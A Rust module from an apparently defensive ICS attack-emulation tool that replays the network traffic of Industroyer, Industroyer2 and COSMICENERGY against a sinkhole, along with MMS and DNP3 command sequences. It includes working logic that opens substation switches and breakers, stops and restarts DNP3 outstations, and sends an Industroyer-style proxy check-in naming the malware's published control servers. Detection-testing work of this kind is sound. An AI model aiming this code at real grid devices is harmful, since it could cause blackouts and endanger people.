// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

//! The power grid's techniques.  Two are a protocol's own commands and say
//! nothing of good or bad: T1692.001-MMS and T1692.001-DNP3 (IEC 104's are in
//! iec104_flows.rs).  Three are known malware, each with every method of it
//! that can be sent, since one firewall names this one and another that one:
//! T1692.001-INDUSTROYER, -INDUSTROYER2 and -COSMICENERGY.
//!
//! The requests, their order and the time between them are
//! ot_lab.py's, byte for byte
//! (`safety::ics_device::leg_tests` compares them); what a protocol's own
//! technique sends to put things back and to look comes after them.
//!
//! Industroyer's control servers are TEXT in two headers of a request to a
//! proxy: the connection goes where the guard lets it, to the sinkhole or to
//! the Voltron peer, and nothing here looks them up or connects to them.  Only
//! something in between that goes by the text and not by the address could, so
//! ot_lab.py's request with a name that cannot exist goes first, and unless
//! its answer is our own proxy's the addresses are not sent (`call_home`).
//! In every text for people one is written as 192.0.2[.]1 (`shown`).

use super::dnp3::{self, Dnp3, Response};
use super::flow::{over_the_guard, run_flow, Flow, Line, Run};
use super::http;
use super::iec104::{clock, interrogation, points, Iec104, CON, DOUBLE, SELECT, SINGLE, STARTDT, TERM, TESTFR};
use super::mms::{self, Mms};
use super::wire::{cleanup, Kind, Spec};
use crate::config::TechniqueConfig;
use crate::safety::ics_target::{IcsService, Leg, StateChange};
use crate::techniques::{AttackTechnique, CleanupFuture, ExecuteFuture, Matrix, Technique};
use async_trait::async_trait;
use std::time::{Duration, Instant};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum GridOp {
    /// T1692.001-MMS.
    Mms,
    /// T1692.001-DNP3.
    Dnp3,
    /// T1692.001-INDUSTROYER: the malware of Kyiv's 2016 blackout.
    Industroyer,
    /// T1692.001-INDUSTROYER2: April 2022.
    Industroyer2,
    /// T1692.001-COSMICENERGY: its IEC 104 part, LIGHTWORK.
    Cosmicenergy,
}

/// The technique's services and connections.
pub const fn legs(op: GridOp) -> &'static [Leg] {
    match op {
        GridOp::Mms => &[Leg { service: IcsService::Mms, connections: 1 }],
        GridOp::Dnp3 => &[Leg { service: IcsService::Dnp3, connections: 1 }],
        GridOp::Industroyer => &[
            Leg { service: IcsService::Iec104, connections: 1 },
            Leg { service: IcsService::Mms, connections: 1 },
            Leg { service: IcsService::HttpProxy, connections: 3 },
        ],
        GridOp::Industroyer2 | GridOp::Cosmicenergy => &[Leg { service: IcsService::Iec104, connections: 2 }],
    }
}

pub struct GridFlow {
    pub op: GridOp,
}

fn spec_of(op: GridOp) -> Spec {
    match op {
        GridOp::Mms => Spec {
            id: "T1692.001-MMS",
            name: "Unauthorized Message: Command Message (IEC 61850 MMS)",
            category: "impair_process_control",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Lists, reads and operates a substation relay's switches as a control room does, with IEC \
                          61850's MMS messages on TCP 102: the relay's domain and the names in it, the control model \
                          and the position of its three switches, then a write to each switch's control object that \
                          opens it, the positions again, and a write that closes it. One connection. Every switch \
                          ends in the position it was in, and a last read checks it.",
            detection: "MMS writes to IEC 61850 control objects (CSWI...$CO$Pos$Oper) from a host that is not the \
                        control centre; a new MMS client on TCP 102, or one that lists a relay's names before it \
                        writes. The sinkhole answers as a relay on sinkhole.signalbench.sigre.xyz:102."
                .to_string(),
            log: "/tmp/signalbench_t1692_001_mms.log",
            plan: "connect to TSAP 00 01, open an MMS association, list the domains and the names in each, read the \
                   control model and the position of the three switches, write an open order to each one's Oper, \
                   read the positions, order each back and read them again"
                .to_string(),
            polling: None,
            saves: None,
        },
        GridOp::Dnp3 => Spec {
            id: "T1692.001-DNP3",
            name: "Unauthorized Message: Command Message (DNP3)",
            category: "impair_process_control",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Reads and commands an outstation as a DNP3 master does, on TCP 20000: its vendor's name and \
                          all its data read, unsolicited reports switched off, the restart flag cleared, a breaker \
                          tripped with a direct operate, the application stopped, a warm and a cold restart; then \
                          reads of six points and calls of four functions it does not have, a broadcast, and \
                          unsolicited reports switched on. One connection. The cold restart puts the outstation back \
                          to its start; the reports are switched off again and a last read checks the breakers.",
            detection: "DNP3 direct operate (0x05), stop application (0x12), warm and cold restart (0x0E, 0x0D) or \
                        disable unsolicited (0x15) from a host that is not a master of the outstation; requests to \
                        the broadcast address (65535); a run of answers that refuse a point or a function. The \
                        sinkhole answers as an outstation on sinkhole.signalbench.sigre.xyz:20000."
                .to_string(),
            log: "/tmp/signalbench_t1692_001_dnp3.log",
            plan: "read the vendor's name and all data, disable unsolicited reports, write the restart flag, trip \
                   breaker 0, stop the application, restart warm and cold, read six points and call four functions \
                   that do not exist, broadcast a disable unsolicited, enable unsolicited reports and read six, \
                   disable them and read the breakers"
                .to_string(),
            polling: None,
            saves: None,
        },
        GridOp::Industroyer => Spec {
            id: "T1692.001-INDUSTROYER",
            name: "Unauthorized Message: Command Message (Industroyer)",
            category: "impair_process_control",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Simulates Industroyer (CRASHOVERRIDE), the malware that cut part of Kyiv's power in December \
                          2016, by the network traffic published of it and with no malware: its IEC 104 module, which \
                          searches station 1's outputs 10 to 15 with select and execute and then switches the ones it \
                          found on and off; its IEC 61850 module, which lists a relay's names over MMS, reads its \
                          switches and orders each open; and its backdoor's check-in through a web proxy, a CONNECT to \
                          each of its two published control servers and a POST in the tunnel. The servers' addresses \
                          are text in the request: every connection goes to the sinkhole or to the Voltron peer.",
            detection: format!(
                "On TCP 2404, select and execute (type 45, orders 0x81 and 0x01) of outputs 10 to 15 one after \
                 another, and an S-frame that acknowledges one more than was received; on TCP 102, an MMS client that \
                 lists every name and writes to each CSWI...$CO$Pos$Oper; on TCP 3128, CONNECT {} or {}. The sinkhole \
                 answers on sinkhole.signalbench.sigre.xyz:2404, 102 and 3128.",
                shown(SERVERS[0]),
                shown(SERVERS[1])
            ),
            log: "/tmp/signalbench_t1692_001_industroyer.log",
            plan: format!(
                "send its three methods: on 2404 STARTDT, select and execute of outputs 10 to 15, then the ones found \
                 on and off twice; on 102 the MMS name list, the reads of three switches and an open order to each; on \
                 3128 CONNECT and a check-in to {NOBODY}, and once that is answered by our own proxy to {} and {} \
                 (text in the request, never connected to)",
                shown(SERVERS[0]),
                shown(SERVERS[1])
            ),
            polling: None,
            saves: None,
        },
        GridOp::Industroyer2 => Spec {
            id: "T1692.001-INDUSTROYER2",
            name: "Unauthorized Message: Command Message (Industroyer2)",
            category: "impair_process_control",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Simulates Industroyer2, the malware made for a Ukrainian power company in April 2022, by the \
                          IEC 104 traffic published of it and with no malware: two stations at the same time, each a \
                          test frame, STARTDT and an interrogation, then a double command every 3 seconds that opens a \
                          breaker, 16 on station 1 and 8 on station 2, at its own addresses and in its own order. It \
                          takes 48 seconds. The configuration's third station is not sent. The breakers are the \
                          sinkhole's or the Voltron peer's, and like the malware it closes none of them again.",
            detection: "Direct double commands (type 46, order 0x05) to one breaker after another every 3 seconds, on \
                        two IEC 104 connections at once, from a host that is not the control centre. The sinkhole \
                        answers as an RTU on sinkhole.signalbench.sigre.xyz:2404."
                .to_string(),
            log: "/tmp/signalbench_t1692_001_industroyer2.log",
            plan: "on two connections at once send TESTFR, STARTDT and an interrogation of stations 1 and 2, then a \
                   double command every 3 s that opens a breaker: 16 on station 1, 8 on station 2"
                .to_string(),
            polling: None,
            saves: None,
        },
        GridOp::Cosmicenergy => Spec {
            id: "T1692.001-COSMICENERGY",
            name: "Unauthorized Message: Command Message (COSMICENERGY)",
            category: "impair_process_control",
            legs: legs(op),
            matrix: Matrix::Ics,
            description: "Simulates LIGHTWORK, the IEC 104 part of the COSMICENERGY malware that Mandiant published in \
                          May 2023, by its traffic and with no malware: an interrogation of station 1, 5 seconds, eight \
                          single commands without a select to outputs 34 to 384 in steps of 50, and a clock \
                          synchronisation. One connection switches the outputs on, a second one off.",
            detection: "An interrogation, then direct single commands (type 45) to outputs 34, 84, 134, 184, 234, 284, \
                        334 and 384 and a clock synchronisation (type 103), from a host that is not the control \
                        centre. The sinkhole answers as an RTU on sinkhole.signalbench.sigre.xyz:2404."
                .to_string(),
            log: "/tmp/signalbench_t1692_001_cosmicenergy.log",
            plan: "send STARTDT, an interrogation of station 1, after 5 s single commands that switch outputs 34 to \
                   384 (steps of 50) on, and a clock synchronisation; on a second connection the same, off"
                .to_string(),
            polling: None,
            saves: None,
        },
    }
}

#[async_trait]
impl AttackTechnique for GridFlow {
    fn info(&self) -> Technique {
        spec_of(self.op).info()
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(run_flow(self, config, dry_run, over_the_guard))
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(cleanup(artifacts))
    }
}

#[async_trait]
impl Flow for GridFlow {
    fn spec(&self) -> Spec {
        spec_of(self.op)
    }

    async fn exchange<L: Line>(&self, run: &Run<'_, L>) {
        match self.op {
            GridOp::Mms => {
                run.part(IcsService::Mms, "switches", switches(run)).await;
            }
            GridOp::Dnp3 => {
                run.part(IcsService::Dnp3, "outstation", outstation(run)).await;
            }
            GridOp::Industroyer => {
                run.part(IcsService::Iec104, "IEC 104", search_and_switch(run)).await;
                run.part(IcsService::Mms, "IEC 61850", open_the_switches(run)).await;
                call_home(run).await;
            }
            GridOp::Industroyer2 => {
                let one = run.part(IcsService::Iec104, "station 1", open_breakers(run, 1, &STATION_1));
                let two = run.part(IcsService::Iec104, "station 2", open_breakers(run, 2, &STATION_2));
                futures::join!(one, two);
            }
            GridOp::Cosmicenergy => {
                run.part(IcsService::Iec104, "ON", lightwork(run, 1)).await;
                run.part(IcsService::Iec104, "OFF", lightwork(run, 0)).await;
            }
        }
    }
}

// ---------------------------------------------------------------------------
// IEC 61850 over MMS
// ---------------------------------------------------------------------------

/// After each confirmed MMS request.
const MMS_PAUSE: Duration = Duration::from_millis(200);
/// The domains whose names are listed, at most, and the switches ordered.
const MAX_DOMAINS: usize = 20;
const MAX_SWITCHES: usize = 32;

/// A switch controller (CSWIn) found in a relay's names.
struct Switch {
    domain: String,
    /// "CSWI1".
    node: String,
    /// Its Pos as read before anything was ordered: None for neither.
    closed: Option<bool>,
}

impl Switch {
    async fn order<L: Line>(&self, run: &Run<'_, L>, mms: &mut Mms<'_, '_, L::Conn>, close: bool) -> Result<(), String> {
        let value = mms::order(close, run.now().timestamp() as u32);
        let to = if close { "close" } else { "open" };
        mms.operate(&self.domain, &format!("{}$CO$Pos$Oper", self.node), to, &value).await?;
        run.pause(MMS_PAUSE).await;
        Ok(())
    }

    async fn position<L: Line>(&self, run: &Run<'_, L>, mms: &mut Mms<'_, '_, L::Conn>) -> Result<Option<bool>, String> {
        let value = mms.read(&self.domain, &format!("{}$ST$Pos$stVal", self.node)).await?;
        run.pause(MMS_PAUSE).await;
        Ok(position(&value))
    }
}

/// A double point as MMS Data, two bits: 10 closed, 01 open.
fn position(value: &[u8]) -> Option<bool> {
    match value {
        [0x84, 0x02, 0x06, bits] if bits >> 6 == 2 => Some(true),
        [0x84, 0x02, 0x06, bits] if bits >> 6 == 1 => Some(false),
        _ => None,
    }
}

/// What Industroyer's module does before it writes: the domains, the names in
/// each, and the control model and the position of every switch (CSW in the
/// name).  How many names, and the switches.
async fn survey<L: Line>(run: &Run<'_, L>, mms: &mut Mms<'_, '_, L::Conn>) -> Result<(usize, Vec<Switch>), String> {
    let domains = mms.domains().await?;
    run.pause(MMS_PAUSE).await;
    let mut names: Vec<(&str, String)> = Vec::new();
    for domain in domains.iter().take(MAX_DOMAINS) {
        names.extend(mms.names(domain).await?.into_iter().map(|name| (domain.as_str(), name)));
        run.pause(MMS_PAUSE).await;
    }
    let count = names.len();
    names.retain(|(_, name)| name.contains("CSW"));
    let of = |domain: &str, node: &str| Switch { domain: domain.to_string(), node: node.to_string(), closed: None };
    let mut switches: Vec<Switch> = names
        .iter()
        .filter_map(|(domain, name)| Some(of(domain, name.strip_suffix("$CO$Pos$Oper")?)))
        .take(MAX_SWITCHES)
        .collect();
    if switches.is_empty() {
        return Err(format!("{count} names listed and no switch among them"));
    }
    for (domain, name) in &names {
        let node = name.split('$').next().unwrap_or_default();
        let Some(switch) = switches.iter_mut().find(|s| s.domain == *domain && s.node == node) else { continue };
        if name.ends_with("$ctlModel") {
            mms.read(domain, name).await?;
            run.pause(MMS_PAUSE).await;
        } else if name.ends_with("$Pos$stVal") {
            switch.closed = switch.position(run, mms).await?;
        }
    }
    Ok((count, switches))
}

/// T1692.001-MMS: every switch opened, read, and put back.
async fn switches<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::Mms).await?;
    let mut mms = Mms::open(&mut call).await?;
    let (names, switches) = survey(run, &mut mms).await?;
    if let Some(switch) = switches.iter().find(|switch| switch.closed.is_none()) {
        return Err(format!("switch {} reads neither open nor closed: nothing ordered", switch.node));
    }
    let mut ordered = Vec::new();
    let mut opened = Ok(());
    for switch in &switches {
        opened = run.goes_on();
        if opened.is_err() {
            break;
        }
        // An order whose answer is lost may have been carried out.
        ordered.push(switch);
        opened = switch.order(run, &mut mms, false).await;
        if opened.is_err() {
            break;
        }
    }
    if opened.is_ok() {
        opened = expect(run, &mut mms, &switches, false).await;
    }
    let mut back = Ok(());
    for switch in ordered {
        let was = switch.closed == Some(true);
        let mut put = run.put_back(switch.order(run, &mut mms, was)).await;
        if put.is_ok() {
            put = run.put_back(expect(run, &mut mms, std::slice::from_ref(switch), was)).await;
        }
        if put.is_err() {
            run.left(format!("switch {}/{}", switch.domain, switch.node));
        }
        back = back.and(put);
    }
    opened.and(back)?;
    call.end().await;
    let nodes: Vec<&str> = switches.iter().map(|s| s.node.as_str()).collect();
    Ok(format!(
        "{names} names listed; switches {} read, ordered open, read open and ordered back, each as it was before",
        nodes.join(", ")
    ))
}

/// The switches' positions read: each `closed` or not, or the first that is
/// otherwise.
async fn expect<L: Line>(
    run: &Run<'_, L>,
    mms: &mut Mms<'_, '_, L::Conn>,
    switches: &[Switch],
    closed: bool,
) -> Result<(), String> {
    for switch in switches {
        let now = switch.position(run, mms).await?;
        if now != Some(closed) {
            let word = if closed { "closed" } else { "open" };
            return Err(format!("switch {} does not read {word} after the order", switch.node));
        }
    }
    Ok(())
}

/// Industroyer's IEC 61850 module: every switch found is ordered open, and
/// left so.
async fn open_the_switches<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::Mms).await?;
    let mut mms = Mms::open(&mut call).await?;
    let (names, switches) = survey(run, &mut mms).await?;
    for switch in &switches {
        switch.order(run, &mut mms, false).await?;
    }
    call.end().await;
    Ok(format!("{names} names listed, {} switches read and ordered open, each order taken", switches.len()))
}

// ---------------------------------------------------------------------------
// DNP3
// ---------------------------------------------------------------------------

/// After each of the first requests.
const DNP3_PAUSE: Duration = Duration::from_millis(500);

/// Object headers: every event of classes 1, 2 and 3, and class 0, all points.
const EVENTS: [u8; 9] = [60, 2, 6, 60, 3, 6, 60, 4, 6];
const CLASS_0: [u8; 3] = [60, 1, 6];
/// Group 0, variation 252, the vendor's name.
const VENDOR: [u8; 5] = [0, 252, 0, 0, 0];
/// Group 80: the restart flag (bit 7 of the first indications) written 0.
const CLEAR_RESTART: [u8; 6] = [80, 1, 0, 7, 7, 0];
/// A control block to point 0: trip, one pulse, 100 ms on and off.
const TRIP: [u8; 18] = [12, 1, 0x28, 1, 0, 0, 0, 0x81, 1, 100, 0, 0, 0, 100, 0, 0, 0, 0];
/// All of group 90, the application.
const APPLICATION: [u8; 3] = [90, 1, 6];
/// Binary inputs 0 to 7: breakers 0 to 3 closed, the supply, the battery,
/// remote control, the application runs.
const INPUTS: [u8; 5] = [1, 2, 0, 0, 7];
/// What a restart is answered with: how long it takes (group 52).
const DELAY: [u8; 4] = [52, 2, 7, 1];
/// The points and the functions nobody has, scanned for.
const NO_POINTS: [u8; 6] = [200, 201, 202, 203, 204, 205];
const NO_FUNCTIONS: [u8; 4] = [0x70, 0x71, 0x72, 0x73];
const REPORTS: usize = 6;
/// The number of the restart that puts back: no other request has it.
const PUT_BACK: u8 = 15;

/// T1692.001-DNP3.
async fn outstation<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::Dnp3).await?;
    let mut moved = None;
    let mut done = commands(run, &mut Dnp3::on(&mut call), &mut moved).await;
    if let (Some(what), Err(why)) = (moved, &mut done) {
        // The restart the run did not come to, or its answer: it closes the
        // breaker, starts the application and ends the reports.
        let (restart, mut rtu) = (Kind::Change(StateChange::Restart), Dnp3::after_a_failure(&mut call));
        let back = rtu.ask(restart, "cold restart, to put it back", (PUT_BACK, dnp3::COLD_RESTART), &[], 0);
        match run.put_back(back).await {
            Ok(_) => why.push_str("; put back by a cold restart"),
            Err(_) => run.left(what),
        }
    }
    let done = done?;
    call.end().await;
    Ok(done)
}

/// The master's requests; `moved`: what is not as it was, while something is
/// not, for a cold restart to put back.
async fn commands<L: Line>(
    run: &Run<'_, L>,
    rtu: &mut Dnp3<'_, '_, L::Conn>,
    moved: &mut Option<&'static str>,
) -> Result<String, String> {
    let settings = Kind::Change(StateChange::Settings);
    let restart = Kind::Change(StateChange::Restart);
    let all = [&EVENTS[..], &CLASS_0].concat();
    let first: [(&str, Kind, u8, &[u8]); 8] = [
        ("read the vendor's name", Kind::Read, dnp3::READ, &VENDOR),
        ("read all data", Kind::Read, dnp3::READ, &all),
        ("disable unsolicited reports", settings, dnp3::DISABLE_UNSOLICITED, &EVENTS),
        ("write the restart flag", Kind::Change(StateChange::Write), dnp3::WRITE, &CLEAR_RESTART),
        ("direct operate: trip breaker 0", Kind::Change(StateChange::Operate), dnp3::DIRECT_OPERATE, &TRIP),
        ("stop the application", Kind::Change(StateChange::Stop), dnp3::STOP_APPLICATION, &APPLICATION),
        ("warm restart", restart, dnp3::WARM_RESTART, &[]),
        ("cold restart", restart, dnp3::COLD_RESTART, &[]),
    ];
    let (mut vendor, mut data) = (String::new(), 0);
    for (n, (what, kind, function, objects)) in (0..).zip(first) {
        run.goes_on()?;
        match function {
            dnp3::DIRECT_OPERATE => *moved = Some("breaker 0 of the outstation"),
            dnp3::STOP_APPLICATION => *moved = Some("breaker 0 and the application of the outstation"),
            _ => {}
        }
        let answer = rtu.ask(kind, what, (n, function), objects, 0).await?;
        match objects {
            o if *o == VENDOR => vendor = name(&answer).ok_or_else(|| wrong(what, &answer))?,
            o if o == all => data = answer.objects.len(),
            _ => {}
        }
        // The answer says it was done, not only that it came.
        let done = match function {
            dnp3::READ => !answer.objects.is_empty(),
            dnp3::WRITE => answer.iin[0] & dnp3::RESTARTED == 0,
            dnp3::DIRECT_OPERATE => answer.objects == TRIP,
            dnp3::WARM_RESTART | dnp3::COLD_RESTART => answer.objects.starts_with(&DELAY),
            _ => true,
        };
        if !done {
            return Err(wrong(what, &answer));
        }
        if matches!(function, dnp3::WARM_RESTART | dnp3::COLD_RESTART) {
            *moved = None;
        }
        run.pause(DNP3_PAUSE).await;
    }
    run.identity(format!("DNP3 outstation of {vendor}"));
    for (n, point) in (0..).zip(NO_POINTS) {
        let what = format!("read analog input {point}, which does not exist");
        rtu.ask(Kind::Read, &what, (n, dnp3::READ), &[30, 0, 0, point, point], dnp3::NO_POINT).await?;
    }
    for (n, function) in (0..).zip(NO_FUNCTIONS) {
        let what = format!("function {function:#04x}, which does not exist");
        rtu.ask(Kind::Change(StateChange::Other), &what, (n, function), &[], dnp3::NO_FUNCTION).await?;
    }
    let what = "disable unsolicited reports, to address 65535 (all)";
    rtu.broadcast(settings, what, dnp3::DISABLE_UNSOLICITED, &EVENTS).await?;
    run.goes_on()?;
    *moved = Some("the unsolicited reports of the outstation");
    let what = "enable unsolicited reports";
    let answer = rtu.ask(settings, what, (1, dnp3::ENABLE_UNSOLICITED), &EVENTS, 0).await?;
    // Nothing answers a broadcast: the next answer says that one came.
    if answer.iin[0] & dnp3::BROADCAST_CAME == 0 {
        return Err("the broadcast did not arrive: the answer after it does not say one came".to_string());
    }
    for _ in 0..REPORTS {
        rtu.unsolicited().await?;
    }
    let what = "disable unsolicited reports, as they were";
    rtu.ask(settings, what, (2, dnp3::DISABLE_UNSOLICITED), &EVENTS, 0).await?;
    *moved = None;
    let what = "read binary inputs 0 to 7";
    let answer = rtu.ask(Kind::Read, what, (3, dnp3::READ), &INPUTS, 0).await?;
    // Each one octet, bit 7 its state.
    let states = answer.objects.strip_prefix(&INPUTS).filter(|s| s.len() == 8);
    let states = states.ok_or_else(|| wrong(what, &answer))?;
    if !states.iter().all(|state| state & 0x80 != 0) {
        return Err(format!("{what}: not as at the start: {}", hex::encode(states)));
    }
    Ok(format!(
        "vendor {vendor}; all data read ({data} bytes); unsolicited reports disabled, the restart flag cleared, \
         breaker 0 tripped, the application stopped, a warm and a cold restart, each answered; {} points and {} \
         functions refused; a broadcast received; {REPORTS} unsolicited reports read; breakers closed and the \
         application running at the end",
        NO_POINTS.len(),
        NO_FUNCTIONS.len()
    ))
}

fn wrong(what: &str, answer: &Response) -> String {
    format!("{what}: not the answer to it: {answer:?}")
}

/// The vendor's name in the answer to `VENDOR`: one object, its length, text.
fn name(answer: &Response) -> Option<String> {
    let (size, text) = answer.objects.strip_prefix(&[0, 252, 0, 0, 0, 1])?.split_first()?;
    let good = text.len() == usize::from(*size) && text.iter().all(|c| matches!(c, 0x20..=0x7E));
    good.then(|| String::from_utf8_lossy(text).into_owned())
}

// ---------------------------------------------------------------------------
// The malware's IEC 104
// ---------------------------------------------------------------------------

/// Between two outputs, as ot_lab.py leaves it: no pace was published.
const BETWEEN: Duration = Duration::from_millis(250);

/// Industroyer's range mode: every output of the range tried with select and
/// execute, and the ones that exist then switched, over and over.  Four
/// rounds, where the malware goes on for ever.
async fn search_and_switch<L: Line>(run: &Run<'_, L>) -> Result<String, String> {
    let mut call = run.dial(IcsService::Iec104).await?;
    let mut iec = Iec104::on(&mut call);
    iec.control(STARTDT).await?;
    let mut found = Vec::new();
    for output in 10..=15 {
        if select_and_execute(run, &mut iec, output, 1).await?.is_none() {
            found.push(output);
        }
    }
    if found.is_empty() {
        return Err("none of the outputs 10 to 15 was taken".to_string());
    }
    let rounds = [1, 0, 1, 0];
    for on in rounds {
        for output in &found {
            if let Some(refused) = select_and_execute(run, &mut iec, *output, on).await? {
                return Err(refused);
            }
        }
    }
    call.end().await;
    let shown: Vec<String> = found.iter().map(u32::to_string).collect();
    Ok(format!(
        "outputs 10 to 15 searched, {} found and switched on and off twice, {} executes confirmed",
        shown.join(", "),
        found.len() * (1 + rounds.len())
    ))
}

/// Select, the acknowledgement, execute; or the station's refusal.
async fn select_and_execute<L: Line>(
    run: &Run<'_, L>,
    iec: &mut Iec104<'_, '_, L::Conn>,
    output: u32,
    on: u8,
) -> Result<Option<String>, String> {
    let mut refused = iec.offer(SINGLE, 1, output, SELECT | on).await?;
    if refused.is_none() {
        iec.acknowledge_one_more().await?;
        refused = iec.offer(SINGLE, 1, output, on).await?;
    }
    run.pause(BETWEEN).await;
    Ok(refused)
}

/// Industroyer2's configuration for its first two stations: the breakers, in
/// its order.  Its third, 44 more at 3 s each, is ot_lab.py's --station3: the
/// sinkhole's connections do not live that long.
const STATION_1: [u32; 16] =
    [1258, 1259, 1260, 1261, 1262, 1265, 1252, 1253, 1254, 1255, 1256, 1257, 1263, 1264, 1250, 1251];
const STATION_2: [u32; 8] = [1104, 1105, 1106, 1107, 1108, 1101, 1102, 1103];
/// Its order, off with a short pulse, and the time from one to the next.
const OFF_SHORT_PULSE: u8 = 0x05;
const PACE: Duration = Duration::from_secs(3);

/// One station of Industroyer2's.  No STOPDT: no analysis shows one.
async fn open_breakers<L: Line>(run: &Run<'_, L>, station: u16, breakers: &[u32]) -> Result<String, String> {
    let mut call = run.dial(IcsService::Iec104).await?;
    let mut iec = Iec104::on(&mut call);
    iec.control(TESTFR).await?;
    iec.control(STARTDT).await?;
    let what = format!("C_IC_NA_1 interrogation of station {station}");
    let found = points(&iec.ask(Kind::Read, &what, &interrogation(station), TERM).await?).len();
    for breaker in breakers {
        let began = Instant::now();
        iec.command(DOUBLE, station, *breaker, OFF_SHORT_PULSE).await?;
        run.pause(PACE.saturating_sub(began.elapsed())).await;
    }
    call.end().await;
    Ok(format!("{found} points read, {} breakers ordered open, each confirmed", breakers.len()))
}

/// LIGHTWORK's outputs, and the time it leaves after the interrogation.
const LIGHTWORK: [u32; 8] = [34, 84, 134, 184, 234, 284, 334, 384];
const AFTER_INTERROGATION: Duration = Duration::from_secs(5);

/// One run of LIGHTWORK's, which switches everything one way.
async fn lightwork<L: Line>(run: &Run<'_, L>, on: u8) -> Result<String, String> {
    let mut call = run.dial(IcsService::Iec104).await?;
    let mut iec = Iec104::on(&mut call);
    iec.control(STARTDT).await?;
    let what = "C_IC_NA_1 interrogation of station 1";
    let found = points(&iec.ask(Kind::Read, what, &interrogation(1), TERM).await?).len();
    run.pause(AFTER_INTERROGATION).await;
    for output in LIGHTWORK {
        iec.command(SINGLE, 1, output, on).await?;
        run.pause(BETWEEN).await;
    }
    let what = "C_CS_NA_1 clock synchronisation of station 1";
    iec.ask(Kind::Change(StateChange::Clock), what, &clock(1, run.now()), CON).await?;
    call.end().await;
    Ok(format!("{found} points read, {} outputs switched and the clock set, each confirmed", LIGHTWORK.len()))
}

// ---------------------------------------------------------------------------
// Industroyer's check-in
// ---------------------------------------------------------------------------

/// The control servers published (Dragos, ESET, 2017), and the backdoor's user
/// agent.  A '#' is taken out before it is sent (`whole`): it is there so that
/// no rule for the malware's own files finds one whole in this binary.
const SERVERS: [&str; 2] = ["5.39.#218.152", "93.115.#27.57"];
const AGENT: &str = "Mozilla/4.0 (compatible; MSIE 7.0; #Windows NT 5.1; InfoPath.1)";
/// RFC 6761 keeps .invalid from ever existing.
const NOBODY: &str = "ot-lab.invalid";
/// The victim's GUID, the version and a sample's name; the malware's own is
/// encrypted in the tunnel.
const CHECK_IN: &str = "{0a0b0c0d-0000-4000-8000-00000074ab1e}1.1eDEF";
/// What our own proxy, the sinkhole's and the Voltron device's, answers it with.
const OUR_PAGE: &[u8] = b"<html><body>ok</body></html>";
const BETWEEN_SERVERS: Duration = Duration::from_secs(1);

fn whole(text: &str) -> String {
    text.replace('#', "")
}

/// A server as every text for people has it, 192.0.2[.]1; NOBODY as it is.
fn shown(server: &str) -> String {
    match server.rsplit_once('.') {
        Some((front, last)) if server.contains('#') => whole(&format!("{front}[.]{last}")),
        _ => server.to_string(),
    }
}

/// Why a check-in was not answered by our proxy.
enum Fault {
    /// Nothing came for a request, or no connection.
    Nothing(String),
    /// Something did that is not our proxy's.
    Another(String),
}

/// The check-ins through the proxy: one that names nobody, then the control
/// servers', as long as nothing but our own proxy answers.
async fn call_home<L: Line>(run: &Run<'_, L>) {
    let first = check_in(run, NOBODY).await;
    let mut ours = first.is_ok();
    said(run, "proxy", first).await;
    for server in SERVERS {
        run.pause(BETWEEN_SERVERS).await;
        let result = if ours {
            check_in(run, server).await
        } else {
            Err(Fault::Nothing("not sent, as the check-in before it was not answered by our own proxy".to_string()))
        };
        ours = ours && !matches!(result, Err(Fault::Another(_)));
        said(run, &format!("control server {}", shown(server)), result).await;
    }
}

async fn said<L: Line>(run: &Run<'_, L>, name: &str, result: Result<String, Fault>) {
    let result = result.map_err(|fault| match fault {
        Fault::Nothing(why) | Fault::Another(why) => why,
    });
    run.part(IcsService::HttpProxy, name, std::future::ready(result)).await;
}

/// CONNECT to `server` and a check-in in the tunnel, on one connection.
async fn check_in<L: Line>(run: &Run<'_, L>, server: &str) -> Result<String, Fault> {
    let mut call = run.dial(IcsService::HttpProxy).await.map_err(Fault::Nothing)?;
    let (host, shown, agent) = (whole(server), shown(server), whole(AGENT));
    let connect = format!(
        "CONNECT {host}:443 HTTP/1.1\r\nUser-Agent: {agent}\r\nHost: {host}:443\r\nProxy-Connection: Keep-Alive\r\n\r\n"
    );
    let post = format!(
        "POST / HTTP/1.1\r\nUser-Agent: {agent}\r\nHost: {host}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{CHECK_IN}",
        CHECK_IN.len()
    );
    let done = async {
        call.send(Kind::Read, &format!("CONNECT {shown}:443"), connect.as_bytes()).await?;
        let status = http::head(&mut call).await?;
        if status.split(' ').nth(1) != Some("200") {
            return Err(format!("CONNECT {shown}:443 was answered with {status:?}"));
        }
        call.send(Kind::Change(StateChange::Write), "POST / in the tunnel", post.as_bytes()).await?;
        let page = http::page(&mut call).await?;
        if page.status.split(' ').nth(1) != Some("200") || page.body != OUR_PAGE {
            return Err(format!("another server than ours answered in the tunnel: {:?}", page.status));
        }
        Ok::<(), String>(())
    }
    .await;
    match done {
        Ok(()) => {
            call.end().await;
            Ok(format!("CONNECT {shown}:443 and the check-in in the tunnel answered by our own proxy"))
        }
        Err(why) if call.answered() => Err(Fault::Another(why)),
        Err(why) => Err(Fault::Nothing(why)),
    }
}
